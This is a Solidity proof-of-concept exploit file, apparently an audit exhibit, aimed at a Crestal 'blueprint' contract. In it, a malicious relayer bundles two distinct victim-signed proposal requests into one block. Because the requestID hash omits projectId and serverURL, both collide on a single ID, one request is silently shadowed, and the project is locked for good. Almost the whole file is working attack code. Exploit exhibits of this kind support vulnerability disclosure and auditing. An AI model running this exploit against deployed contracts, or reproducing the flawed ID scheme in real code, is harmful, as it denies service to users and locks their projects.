// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L03_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("broken_invariant", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attackerRelayer = address(0xBEEF);

        // Victim legitimately signs two COMPLETELY distinct proposal requests:
        // different projectId AND different serverURL, same standard base64RecParam.
        bytes32 pidA = bytes32(uint256(0x1111));
        bytes32 pidB = bytes32(uint256(0x2222));
        string memory base64RecParam = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1fQ";
        string memory urlA = "https://serverA.crestal.network";
        string memory urlB = "https://serverB.crestal.network";

        bytes32 dA = blueprint.getRequestProposalDigest(pidA, base64RecParam, urlA);
        (uint8 vA, bytes32 rA, bytes32 sA) = vm.sign(pk, dA);
        bytes memory sigA = abi.encodePacked(rA, sA, vA);

        bytes32 dB = blueprint.getRequestProposalDigest(pidB, base64RecParam, urlB);
        (uint8 vB, bytes32 rB, bytes32 sB) = vm.sign(pk, dB);
        bytes memory sigB = abi.encodePacked(rB, sB, vB);

        // sanity: the two signed payloads are genuinely different
        assertTrue(dA != dB, "digests must differ");
        assertTrue(keccak256(sigA) != keccak256(sigB), "signatures must differ");

        // Malicious relayer bundles both signed requests into the same block
        vm.startPrank(attackerRelayer);
        bytes32 reqA = blueprint.createProjectIDAndProposalRequestWithSig(pidA, base64RecParam, urlA, sigA);
        bytes32 reqB = blueprint.createProjectIDAndProposalRequestWithSig(pidB, base64RecParam, urlB, sigB);
        vm.stopPrank();

        assertTrue(reqA != 0 && reqB != 0, "both submissions should succeed");

        // INVARIANT BROKEN: two distinct signed requests collapse into one requestID
        // (requestID hash omits projectId and serverURL and salts only with block.timestamp)
        assertEq(reqA, reqB, "no collision: requestIDs unique per signed payload (bug absent)");

        // Both projects now share the exact same requestProposalID onchain:
        // a backend/solver keyed by requestID cannot distinguish or service both.
        (, bytes32 propA,) = blueprint.getProjectInfo(pidA);
        (, bytes32 propB,) = blueprint.getProjectInfo(pidB);
        assertEq(propA, reqA, "project A requestProposalID");
        assertEq(propB, reqA, "project B requestProposalID");
        assertEq(propA, propB, "two distinct requests share a single requestID");

        // Protocol counted 2 requests, but only 1 distinct requestID exists onchain:
        // one of the victim's requests is silently shadowed and can never be serviced.
        assertEq(blueprint.totalProposalRequest(), 2, "two requests were counted");
        assertEq(blueprint.getLatestProposalRequestID(victim), reqA, "only one request is trackable");

        // The shadowed request can never be re-issued: the project is permanently locked
        vm.prank(victim);
        vm.expectRevert("projectId already exists");
        blueprint.createProjectIDAndProposalRequest(pidA, base64RecParam, urlA);
    }
}
